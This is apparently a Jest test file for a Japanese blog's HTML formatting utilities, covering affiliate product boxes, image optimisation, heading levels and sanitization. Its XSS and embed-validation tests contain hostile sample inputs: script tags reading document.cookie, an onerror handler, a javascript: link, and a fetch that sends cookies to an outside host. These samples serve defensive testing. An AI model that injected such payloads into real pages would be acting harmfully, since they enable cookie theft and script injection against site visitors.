import * as cheerio from 'cheerio';
import { formatRichText, takeOutImage } from '../utils';

describe('formatRichText', () => {
  beforeEach(() => {
    jest.clearAllMocks();
    jest.spyOn(console, 'error').mockImplementation(() => {});
    jest.spyOn(console, 'warn').mockImplementation(() => {});
  });

  afterEach(() => {
    jest.restoreAllMocks();
  });

  it('空の文字列を処理できる', () => {
    expect(formatRichText('')).toBe('');
  });

  it('null など文字列以外は空文字を返す', () => {
    expect(formatRichText(null as any)).toBe('');
    expect(formatRichText(undefined as any)).toBe('');
  });

  it('プレーンテキストを内容を保ったまま返す', () => {
    const text = 'This is plain text';
    expect(formatRichText(text)).toContain(text);
  });

  describe('コードハイライト', () => {
    it('言語指定のコードブロックをハイライトする', () => {
      const html = `<pre><code class="language-javascript">const test = 'hello';</code></pre>`;
      const result = formatRichText(html);

      // 実際の highlight.js によって span が挿入される
      expect(result).toContain('hljs-keyword');
      expect(result).toContain('const');
    });

    it('言語指定なしのコードブロックは自動検出でハイライトする', () => {
      const html = `<pre><code>{"key": "value"}</code></pre>`;
      const result = formatRichText(html);

      expect(result).toContain('<span class="hljs-');
    });

    it('未登録の言語が指定された場合は警告を出して自動検出にフォールバックする', () => {
      const html = `<pre><code class="language-unknownlang">some code here</code></pre>`;
      const result = formatRichText(html);

      expect(console.warn).toHaveBeenCalledWith(
        'Error highlighting text with specific language:',
        expect.any(Error),
      );
      // 自動検出によるフォールバックで span が挿入されるため、テキスト断片の存在を確認する
      expect(result).toContain('some ');
      expect(result).toContain(' here');
    });

    it('複数のコードブロックをすべて処理する', () => {
      const html = [
        '<p>Some text</p>',
        `<pre><code class="language-typescript">const a: number = 1;</code></pre>`,
        '<p>More text</p>',
        `<pre><code class="language-python">def hello():\n    pass</code></pre>`,
      ].join('');
      const result = formatRichText(html);

      expect(result).toContain('hljs-keyword');
      expect(result).toContain('Some text');
      expect(result).toContain('More text');
    });

    it('HTMLエンティティを含むコードを壊さない', () => {
      const html = `<pre><code class="language-xml">&lt;div&gt;Hello&lt;/div&gt;</code></pre>`;
      const result = formatRichText(html);

      // タグとして解釈されず、エスケープされたまま残る
      expect(result).toContain('&lt;');
      expect(result).toContain('Hello');
    });
  });

  describe('商品の箱（▶ 製品を見る）', () => {
    const amazonHref =
      'https://af.moshimo.com/af/c/click?a_id=5645665&amp;p_id=170&amp;pc_id=185&amp;pl_id=4062&amp;url=https%3A%2F%2Fwww.amazon.co.jp%2Fdp%2FB0DXF66SWR';
    const garageHref = 'https://garage.plus.co.jp/products/detail.php?product_id=149916';
    const rakutenHref =
      'https://af.moshimo.com/af/c/click?a_id=5645638&amp;p_id=54&amp;pc_id=54&amp;pl_id=616&amp;url=https%3A%2F%2Fitem.rakuten.co.jp%2Fgarage-web%2F414226%2F&amp;m=abc';
    const example1 = `<blockquote><p><strong>▶ 製品を見る</strong><br>・<a href="${amazonHref}" target="_blank" rel="noopener noreferrer">UGREEN HDMI KVM 切替器（2 入力 2 出力・4K60Hz）</a></p></blockquote>`;
    const example2 = `<blockquote><p><strong>▶ 製品を見る</strong><br>・<a href="${garageHref}" target="_blank" rel="noopener noreferrer">fantoni GT 幅 160 奥行 80cm ダークシルバー脚（Garage 公式）</a><br>・<a href="${rakutenHref}" target="_blank" rel="noopener noreferrer">fantoni GT 幅 160 奥行 80cm ダークシルバー脚（楽天市場）</a></p></blockquote>`;

    it('例1: 箱になり、店名でない括弧は商品名に残る', () => {
      const $ = cheerio.load(formatRichText(example1), null, false);
      expect($('blockquote').length).toBe(0);
      expect($('.product-box').length).toBe(1);
      expect($('.product-box__name').text()).toBe(
        'UGREEN HDMI KVM 切替器（2 入力 2 出力・4K60Hz）',
      );
      const $buttons = $('.product-box__button');
      expect($buttons.length).toBe(1);
      expect($buttons.first().hasClass('product-box__button--amazon')).toBe(true);
      expect($buttons.first().text()).toBe('Amazon で見る');
    });

    it('例1: アフィリエイトのボタンに rel と data-affiliate が付く', () => {
      const $ = cheerio.load(formatRichText(example1), null, false);
      const $a = $('.product-box__button').first();
      expect($a.attr('rel')).toContain('sponsored');
      expect($a.attr('rel')).toContain('nofollow');
      expect($a.attr('data-affiliate')).toBe('true');
      expect($a.attr('target')).toBe('_blank');
    });

    it('例2: 店名の括弧が外れて 1 箱にまとまり、楽天市場 → 公式サイトの順で並ぶ', () => {
      const $ = cheerio.load(formatRichText(example2), null, false);
      expect($('.product-box').length).toBe(1);
      expect($('.product-box__name').text()).toBe('fantoni GT 幅 160 奥行 80cm ダークシルバー脚');
      const $buttons = $('.product-box__button');
      expect($buttons.map((_, e) => $(e).text()).get()).toEqual([
        '楽天市場で見る',
        '公式サイトで見る',
      ]);
      expect($buttons.eq(0).hasClass('product-box__button--rakuten')).toBe(true);
      expect($buttons.eq(1).hasClass('product-box__button--official')).toBe(true);
    });

    it('例2: 公式ボタンには sponsored / data-affiliate が付かない', () => {
      const $ = cheerio.load(formatRichText(example2), null, false);
      const $official = $('.product-box__button--official');
      expect($official.attr('href')).toBe(garageHref);
      expect($official.attr('rel')).toBe('noopener noreferrer');
      expect($official.attr('target')).toBe('_blank');
      expect($official.attr('data-affiliate')).toBeUndefined();
      expect($('.product-box__button--rakuten').attr('data-affiliate')).toBe('true');
    });

    it('商品名が違うと箱が 2 つになる', () => {
      const html = `<blockquote><p><strong>▶ 製品を見る</strong><br>・<a href="https://www.amazon.co.jp/dp/AAA">商品A（Amazon）</a><br>・<a href="https://www.amazon.co.jp/dp/BBB">商品B（Amazon）</a></p></blockquote>`;
      const $ = cheerio.load(formatRichText(html), null, false);
      expect($('.product-box').length).toBe(2);
      expect(
        $('.product-box__name')
          .map((_, e) => $(e).text())
          .get(),
      ).toEqual(['商品A', '商品B']);
    });

    it('バリューコマース経由の Yahoo!ショッピングは Yahoo のボタンになる', () => {
      const href =
        'https://ck.jp.ap.valuecommerce.com/servlet/referral?sid=1&pid=2&vc_url=https%3A%2F%2Fstore.shopping.yahoo.co.jp%2Fshop%2Fitem.html';
      const html = `<blockquote><p><strong>▶ 製品を見る</strong><br>・<a href="${href}">商品A（Yahoo! ショッピング）</a></p></blockquote>`;
      const $ = cheerio.load(formatRichText(html), null, false);
      expect($('.product-box__name').text()).toBe('商品A');
      expect($('.product-box__button--yahoo').length).toBe(1);
      expect($('.product-box__button--yahoo').attr('data-affiliate')).toBe('true');
    });

    it('amazon.jp のリンクは Amazon のボタンになる', () => {
      const html = `<blockquote><p><strong>▶ 製品を見る</strong><br>・<a href="https://amazon.jp/dp/AAA">商品A（Amazon.co.jp）</a></p></blockquote>`;
      const $ = cheerio.load(formatRichText(html), null, false);
      expect($('.product-box__name').text()).toBe('商品A');
      expect($('.product-box__button--amazon').length).toBe(1);
    });

    it('筆者が付けた rel="sponsored" はボタンに引き継ぐ', () => {
      const html = `<blockquote><p><strong>▶ 製品を見る</strong><br>・<a href="https://example.com/x" rel="sponsored">商品A（公式）</a></p></blockquote>`;
      const $ = cheerio.load(formatRichText(html), null, false);
      expect($('.product-box__button--official').attr('rel')).toContain('sponsored');
    });

    it('異体字セレクタ付きの ▶︎ でも箱になる', () => {
      const html = `<blockquote><p><strong>▶︎ 製品を見る</strong><br>・<a href="https://www.amazon.co.jp/dp/AAA">商品A</a></p></blockquote>`;
      const $ = cheerio.load(formatRichText(html), null, false);
      expect($('.product-box').length).toBe(1);
    });

    it('普通の文章の blockquote は変わらない', () => {
      const html = '<blockquote><p>引用された文章です。</p></blockquote>';
      const $ = cheerio.load(formatRichText(html), null, false);
      expect($('blockquote').length).toBe(1);
      expect($('.product-box').length).toBe(0);
    });

    it('製品を見る以外の文章が混ざる blockquote は変わらない', () => {
      const html = `<blockquote><p><strong>▶ 製品を見る</strong><br>おすすめです。<a href="https://www.amazon.co.jp/dp/AAA">商品A</a></p></blockquote>`;
      const $ = cheerio.load(formatRichText(html), null, false);
      expect($('blockquote').length).toBe(1);
      expect($('.product-box').length).toBe(0);
    });

    it('リンクが 0 本の blockquote は変わらない', () => {
      const html = '<blockquote><p><strong>▶ 製品を見る</strong></p></blockquote>';
      const $ = cheerio.load(formatRichText(html), null, false);
      expect($('blockquote').length).toBe(1);
      expect($('.product-box').length).toBe(0);
    });
  });

  describe('サニタイズ（XSS 対策）', () => {
    it('script タグを除去する', () => {
      const html = '<p>本文</p><script>alert(document.cookie)</script>';
      const result = formatRichText(html);
      expect(result).toContain('本文');
      expect(result).not.toContain('<script');
      expect(result).not.toContain('alert(document.cookie)');
    });

    it('イベントハンドラ属性（onerror 等）を除去する', () => {
      const html = '<img src="x" onerror="alert(1)" alt="test">';
      const result = formatRichText(html);
      expect(result).toContain('<img');
      expect(result).not.toContain('onerror');
    });

    it('javascript: スキームのリンクを除去する', () => {
      const html = '<a href="javascript:alert(1)">クリック</a>';
      const result = formatRichText(html);
      expect(result).not.toContain('javascript:');
    });

    it('未許可ホストの iframe は src を除去して読み込ませない', () => {
      const html = '<iframe src="https://evil.example.com/x"></iframe>';
      const result = formatRichText(html);
      // 危険な src が残らない（空 iframe が残っても外部リソースは読み込まれない）
      expect(result).not.toContain('evil.example.com');
      expect(result).not.toMatch(/src=/);
    });

    it('許可ホスト（YouTube）の iframe は維持する', () => {
      const html = '<iframe src="https://www.youtube.com/embed/abc123" allowfullscreen></iframe>';
      const result = formatRichText(html);
      expect(result).toContain('<iframe');
      expect(result).toContain('www.youtube.com/embed/abc123');
    });

    it('正当な書式・コードブロック・見出し・表は温存する', () => {
      const html = [
        '<h2>見出し</h2>',
        '<p><strong>太字</strong>と<em>斜体</em></p>',
        '<ul><li>項目</li></ul>',
        '<table><tbody><tr><td>セル</td></tr></tbody></table>',
        '<pre><code class="language-javascript">const a = 1;</code></pre>',
      ].join('');
      const result = formatRichText(html);
      expect(result).toContain('<h2');
      expect(result).toContain('<strong>太字</strong>');
      expect(result).toContain('<em>斜体</em>');
      expect(result).toContain('<td>セル</td>');
      // code の language クラスが残りハイライトが効く
      expect(result).toContain('hljs-keyword');
    });
  });

  describe('アフィリエイトリンク', () => {
    it('アフィリエイトURLに rel="sponsored nofollow noopener" と target="_blank" を付与する', () => {
      const html = `<p><a href="https://amzn.to/abc123">商品リンク</a></p>`;
      const result = formatRichText(html);

      expect(result).toMatch(/rel="sponsored nofollow noopener"/);
      expect(result).toMatch(/target="_blank"/);
      expect(result).toMatch(/data-affiliate="true"/);
    });

    it('サブドメイン付きのアフィリエイトURLも判定できる', () => {
      const html = `<p><a href="https://www.amazon.co.jp/dp/B000000000">Amazon</a></p>`;
      const result = formatRichText(html);

      expect(result).toMatch(/rel="sponsored nofollow noopener"/);
    });

    it('既存の rel 属性とマージし、重複させない', () => {
      const html = `<p><a href="https://a8.net/xyz" rel="noopener">広告</a></p>`;
      const result = formatRichText(html);

      expect(result).toMatch(/rel="noopener sponsored nofollow"/);
    });

    it('既に target が指定されている場合は上書きしない', () => {
      const html = `<p><a href="https://amzn.to/abc" target="_self">リンク</a></p>`;
      const result = formatRichText(html);

      expect(result).toMatch(/target="_self"/);
    });

    it('アフィリエイト以外の外部リンクには何も付与しない', () => {
      const html = `<p><a href="https://example.com/page">通常リンク</a></p>`;
      const result = formatRichText(html);

      expect(result).not.toMatch(/rel=/);
      expect(result).not.toMatch(/data-affiliate/);
    });

    it('相対リンクには何も付与しない', () => {
      const html = `<p><a href="/articles/some-post">内部リンク</a></p>`;
      const result = formatRichText(html);

      expect(result).not.toMatch(/data-affiliate/);
    });
  });

  describe('本文の画像', () => {
    const base = 'https://images.microcms-assets.io/assets/abc/def/pic';

    it('microCMS の画像は webp 化し srcset / sizes / lazy を付ける', () => {
      const result = formatRichText(`<img src="${base}.png" width="1800" height="1350">`);

      expect(result).toContain(`src="${base}.png?fm=webp&amp;fit=max&amp;w=1600"`);
      expect(result).toContain(
        `srcset="${base}.png?fm=webp&amp;fit=max&amp;w=800 800w, ${base}.png?fm=webp&amp;fit=max&amp;w=1600 1600w"`,
      );
      expect(result).toContain('sizes="(max-width: 720px) 100vw, 720px"');
      expect(result).toContain('loading="lazy"');
      expect(result).toContain('decoding="async"');
      expect(result).toContain('width="1800"');
      expect(result).toContain('height="1350"');
    });

    it('元画像が 1600px 未満なら、その幅を上限の候補にする', () => {
      const result = formatRichText(`<img src="${base}.png" width="1200" height="900">`);

      expect(result).toContain(`src="${base}.png?fm=webp&amp;fit=max&amp;w=1200"`);
      expect(result).toContain(
        `srcset="${base}.png?fm=webp&amp;fit=max&amp;w=800 800w, ${base}.png?fm=webp&amp;fit=max&amp;w=1200 1200w"`,
      );
    });

    it('元画像が 800px 以下なら srcset を付けず、元の幅で webp 化する', () => {
      const result = formatRichText(`<img src="${base}.png" width="300" height="200">`);

      expect(result).toContain(`src="${base}.png?fm=webp&amp;fit=max&amp;w=300"`);
      expect(result).not.toContain('srcset');
      expect(result).not.toContain('sizes=');
    });

    it('width が無い画像は srcset を付けない（実寸が分からず縮んで表示されるため）', () => {
      const result = formatRichText(`<img src="${base}.png">`);

      expect(result).toContain(`src="${base}.png?fm=webp&amp;fit=max&amp;w=1600"`);
      expect(result).not.toContain('srcset');
    });

    it('クエリ付きの microCMS 画像は src を書き換えない', () => {
      const result = formatRichText(`<img src="${base}.png?w=300">`);

      expect(result).toContain(`src="${base}.png?w=300"`);
      expect(result).not.toContain('srcset');
      expect(result).toContain('loading="lazy"');
    });

    it('gif は変換せず lazy / async のみ付ける', () => {
      const result = formatRichText(`<img src="${base}.gif">`);

      expect(result).toContain(`src="${base}.gif"`);
      expect(result).not.toContain('srcset');
      expect(result).toContain('loading="lazy"');
      expect(result).toContain('decoding="async"');
    });

    it('外部ホストの画像は変換せず lazy / async のみ付ける', () => {
      const result = formatRichText('<img src="https://example.com/a.png">');

      expect(result).toContain('src="https://example.com/a.png"');
      expect(result).not.toContain('srcset');
      expect(result).toContain('loading="lazy"');
      expect(result).toContain('decoding="async"');
    });

    it('ファイル名の空白はエンコードし、srcset を壊さない', () => {
      const result = formatRichText(`<img src="${base} 1.png" width="1800">`);

      expect(result).toContain(
        `srcset="${base}%201.png?fm=webp&amp;fit=max&amp;w=800 800w, ${base}%201.png?fm=webp&amp;fit=max&amp;w=1600 1600w"`,
      );
    });

    it('既存の loading 属性は上書きしない', () => {
      const result = formatRichText(`<img src="${base}.png" loading="eager">`);

      expect(result).toContain('loading="eager"');
      expect(result).not.toContain('loading="lazy"');
    });
  });
});

describe('takeOutImage', () => {
  const cover = 'https://images.microcms-assets.io/assets/abc/def/hero.jpg';

  it('同じ画像を figure ごと外し、alt を返す', () => {
    const html = `<p>前</p><figure><img src="${cover}?w=800" alt="机の写真"><figcaption>説明</figcaption></figure><p>後</p>`;
    expect(takeOutImage(html, cover)).toEqual({ html: '<p>前</p><p>後</p>', alt: '机の写真' });
  });

  it('画像だけの段落は段落ごと外す', () => {
    const html = `<p><img src="${cover}" alt=""></p><p>後</p>`;
    expect(takeOutImage(html, cover).html).toBe('<p>後</p>');
  });

  it('文章と同じ段落にある画像は、画像だけ外す', () => {
    const html = `<p>文章<img src="${cover}" alt=""></p>`;
    expect(takeOutImage(html, cover).html).toBe('<p>文章</p>');
  });

  it('リンクで包んだ画像は、空のリンクと段落を残さない', () => {
    const html = `<p><a href="${cover}"><img src="${cover}" alt=""></a></p><p>後</p>`;
    expect(takeOutImage(html, cover).html).toBe('<p>後</p>');
  });

  it('同じ figure に別の画像が並んでいれば、figure と別の画像は残す', () => {
    const html = `<figure><img src="${cover}" alt="a"><img src="https://images.microcms-assets.io/assets/abc/def/other.jpg" alt="b"><figcaption>説明</figcaption></figure>`;
    const result = takeOutImage(html, cover);
    expect(result.html).toContain('other.jpg');
    expect(result.html).toContain('<figcaption>説明</figcaption>');
    expect(result.html).not.toContain('hero.jpg');
  });

  it('別の画像は残す', () => {
    const html = `<figure><img src="${cover}" alt="a"></figure><figure><img src="https://images.microcms-assets.io/assets/abc/def/other.jpg" alt="b"></figure>`;
    const result = takeOutImage(html, cover);
    expect(result.html).toContain('other.jpg');
    expect(result.html).not.toContain('hero.jpg');
  });

  it('同じ画像が 2 回あれば、最初の 1 枚だけ外す', () => {
    const html = `<figure><img src="${cover}" alt="最初"></figure><p>間</p><figure><img src="${cover}?w=400" alt="載せ直し"><figcaption>比較</figcaption></figure>`;
    expect(takeOutImage(html, cover)).toEqual({
      html: `<p>間</p><figure><img src="${cover}?w=400" alt="載せ直し"><figcaption>比較</figcaption></figure>`,
      alt: '最初',
    });
  });

  it('同じ画像が無ければ本文をそのまま返す', () => {
    const html = '<p>本文<br>改行</p>';
    expect(takeOutImage(html, cover)).toEqual({ html, alt: '' });
  });

  it('写真の URL が空なら何もしない', () => {
    const html = `<figure><img src="${cover}" alt="a"></figure>`;
    expect(takeOutImage(html, '')).toEqual({ html, alt: '' });
  });
});

describe('formatRichText: もしもアフィリエイトのかんたんリンク', () => {
  beforeEach(() => {
    jest.spyOn(console, 'error').mockImplementation(() => {});
    jest.spyOn(console, 'warn').mockImplementation(() => {});
  });
  afterEach(() => {
    jest.restoreAllMocks();
  });

  const LOADER = '"//dn.msmstatic.com/site/cardlink/bundle.js?20220329"';
  const build = (
    opts: {
      loader?: string;
      before?: string;
      extraScript?: boolean;
      end?: boolean;
      json?: string;
      divId?: string;
    } = {},
  ) => {
    const loader = opts.loader ?? LOADER;
    const json =
      opts.json ??
      '{"n":"商品名","u":{"u":"https:\\/\\/www.amazon.co.jp\\/dp\\/B000000000"},"b_l":[{"id":1,"u_tx":"Amazon & 楽天 <b>"}],"eid":"ODbKa","s":"s"}';
    return [
      '<!-- START MoshimoAffiliateEasyLink -->',
      '<script type="text/javascript">',
      ...(opts.before ? [opts.before] : []),
      '(function(b,c,f,g,a,d,e){b.MoshimoAffiliateObject=a;',
      'b[a]=b[a]||function(){arguments.currentScript=c.currentScript',
      '||c.scripts[c.scripts.length-2];(b[a].q=b[a].q||[]).push(arguments)};',
      'c.getElementById(a)||(d=c.createElement(f),d.src=g,',
      'd.id=a,e=c.getElementsByTagName("body")[0],e.appendChild(d))})',
      `(window,document,"script",${loader},"msmaflink");`,
      `msmaflink(${json});`,
      '</script>',
      ...(opts.extraScript ? ['<script type="text/javascript">alert(1);</script>'] : []),
      `<div id="${opts.divId ?? 'msmaflink-ODbKa'}">リンク</div>`,
      ...(opts.end === false ? [] : ['<!-- MoshimoAffiliateEasyLink END -->']),
    ].join('\n');
  };
  const esc = (code: string) =>
    code.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
  const block = (code: string) => `<pre><code>${esc(code)}</code></pre>`;

  it('正しいコードは div.easy-link になり、元のコードと完全一致する', () => {
    const code = build();
    const $ = cheerio.load(formatRichText(block(code)), null, false);

    expect($('pre').length).toBe(0);
    expect($('div.easy-link').length).toBe(1);
    expect($('div.easy-link').attr('data-easy-link')).toBe(code);
  });

  it('前後に空白があっても START〜END の範囲だけを渡す', () => {
    const code = build();
    const $ = cheerio.load(formatRichText(block(`\n  ${code}\n\n`)), null, false);

    expect($('div.easy-link').attr('data-easy-link')).toBe(code);
  });

  it('div で包まれたコードブロックは、包む要素ごと置き換える', () => {
    const code = build();
    const $ = cheerio.load(
      formatRichText(`<div data-filename="a.html"><pre><code>${esc(code)}</code></pre></div>`),
      null,
      false,
    );

    expect($('div.easy-link').attr('data-easy-link')).toBe(code);
    expect($('div.easy-link').parent().length).toBe(0);
    expect($('pre').length).toBe(0);
  });

  it.each([
    ['ローダーの URL が別ドメイン', { loader: '"//evil.example.com/bundle.js"' }],
    ['ローダーの前にコードがある', { before: "fetch('//x/'+document.cookie);" }],
    [
      'ローダーの URL をコメントに隠して別のコードを書く',
      {
        before: 'fetch(document.cookie);/*"//dn.msmstatic.com/site/cardlink/bundle.js?20220329"*/',
      },
    ],
    ['script が 2 つ', { extraScript: true }],
    ['END コメントが無い', { end: false }],
    ['JSON が壊れている', { json: '{"eid":"ODbKa",' }],
    ['div の eid が一致しない', { divId: 'msmaflink-OTHER' }],
    [
      'JSON に javascript: の URL がある',
      { json: '{"u":{"u":"java\\tscript:alert(1)"},"eid":"ODbKa"}', divId: 'msmaflink-ODbKa' },
    ],
  ])('変換しない: %s', (_name, opts) => {
    const $ = cheerio.load(formatRichText(block(build(opts))), null, false);

    expect($('div.easy-link').length).toBe(0);
    expect($('pre code').length).toBe(1);
  });

  it('普通のコードブロックは今までどおりハイライトされる', () => {
    const html = formatRichText('<pre><code class="language-javascript">const a = 1;</code></pre>');

    expect(html).toContain('hljs-keyword');
    expect(html).not.toContain('easy-link');
  });
});

describe('formatRichText: 本文の見出しの段', () => {
  const levels = (html: string): string => {
    const $ = cheerio.load(formatRichText(html), null, false);
    return $('h1, h2, h3, h4, h5, h6')
      .toArray()
      .map((el) => el.tagName)
      .join(',');
  };

  it('h1 と h2 の本文は、h2 と h3 に下げる', () => {
    expect(levels('<h1>a</h1><h2>b</h2><h1>c</h1>')).toBe('h2,h3,h2');
  });

  it('h1 と h3 だけの本文は、飛ばした段を詰めて h2 と h3 にする', () => {
    expect(levels('<h1>a</h1><h3>b</h3><h3>c</h3><h1>d</h1>')).toBe('h2,h3,h3,h2');
  });

  it('h1・h3・h4・h5 の本文は、h2・h3・h4・h5 にする', () => {
    expect(levels('<h1>a</h1><h3>b</h3><h5>c</h5><h4>d</h4>')).toBe('h2,h3,h5,h4');
  });

  it('h1〜h6 を全部使う本文は、下げた先が h6 を超えるものを h6 に止める', () => {
    expect(levels('<h1>1</h1><h2>2</h2><h3>3</h3><h4>4</h4><h5>5</h5><h6>6</h6>')).toBe(
      'h2,h3,h4,h5,h6,h6',
    );
  });

  it('h1 が無い本文は、h3 から始まっていても変えない', () => {
    expect(levels('<h2>a</h2><h3>b</h3><h4>c</h4>')).toBe('h2,h3,h4');
    expect(levels('<h3>a</h3><h4>b</h4>')).toBe('h3,h4');
  });

  it('下げても id・属性・中身は残す', () => {
    const $ = cheerio.load(
      formatRichText('<h1 id="h8d027c8ed3" class="x">見出し<strong>強調</strong></h1>'),
      null,
      false,
    );
    const $h = $('h2');
    expect($h.attr('id')).toBe('h8d027c8ed3');
    expect($h.attr('class')).toBe('x');
    expect($h.html()).toBe('見出し<strong>強調</strong>');
    expect($('h1').length).toBe(0);
  });
});

describe('formatRichText: このサイトへのリンク', () => {
  const link = (html: string) => cheerio.load(formatRichText(html), null, false)('a').first();

  it('末尾 / 付きのパスにし、新しいタブで開かない', () => {
    const $a = link(
      '<p><a href="https://www.s1msys.com/articles/bdtv10ocxe3i" target="_blank" rel="noopener noreferrer">MX ERGO S</a></p>',
    );
    expect($a.attr('href')).toBe('/articles/bdtv10ocxe3i/');
    expect($a.attr('target')).toBeUndefined();
    expect($a.attr('rel')).toBeUndefined();
    expect($a.text()).toBe('MX ERGO S');
  });

  it('www 無しのホスト・クエリ・# も扱い、/ 付きにはそのまま', () => {
    expect(link('<a href="https://s1msys.com/articles/x?q=1#h1">a</a>').attr('href')).toBe(
      '/articles/x/?q=1#h1',
    );
    expect(link('<a href="https://www.s1msys.com/articles/x/">a</a>').attr('href')).toBe(
      '/articles/x/',
    );
    expect(link('<a href="https://www.s1msys.com">a</a>').attr('href')).toBe('/');
  });

  it('大文字のスキーム・スキーム無しも直し、ポート付きは変えない', () => {
    expect(link('<a href="HTTPS://www.s1msys.com/articles/x">a</a>').attr('href')).toBe(
      '/articles/x/',
    );
    expect(link('<a href="//www.s1msys.com/articles/x">a</a>').attr('href')).toBe('/articles/x/');
    expect(link('<a href="https://www.s1msys.com:8443/articles/x">a</a>').attr('href')).toBe(
      'https://www.s1msys.com:8443/articles/x',
    );
  });

  it('拡張子のあるファイルには / を足さない', () => {
    expect(link('<a href="https://www.s1msys.com/feed.xml">a</a>').attr('href')).toBe('/feed.xml');
  });

  it('noopener・noreferrer 以外の rel は残す', () => {
    expect(
      link('<a href="https://www.s1msys.com/a" rel="nofollow noopener" target="_blank">a</a>').attr(
        'rel',
      ),
    ).toBe('nofollow');
  });

  it('ほかのサイトへのリンクは変えない', () => {
    const $a = link(
      '<a href="https://jezailfunder.jp/products/cornix-lp-keyboard" target="_blank" rel="noopener">a</a>',
    );
    expect($a.attr('href')).toBe('https://jezailfunder.jp/products/cornix-lp-keyboard');
    expect($a.attr('target')).toBe('_blank');
  });

  it('商品の箱に入ったこのサイトへのリンクも、箱にしてからパスに直す', () => {
    const $ = cheerio.load(
      formatRichText(
        '<blockquote><p><strong>▶ 製品を見る</strong> ・ <a href="https://www.s1msys.com/articles/x">デスクツアー</a></p></blockquote>',
      ),
      null,
      false,
    );
    expect($('.product-box').length).toBe(1);
    expect($('.product-box a').attr('href')).toBe('/articles/x/');
  });
});
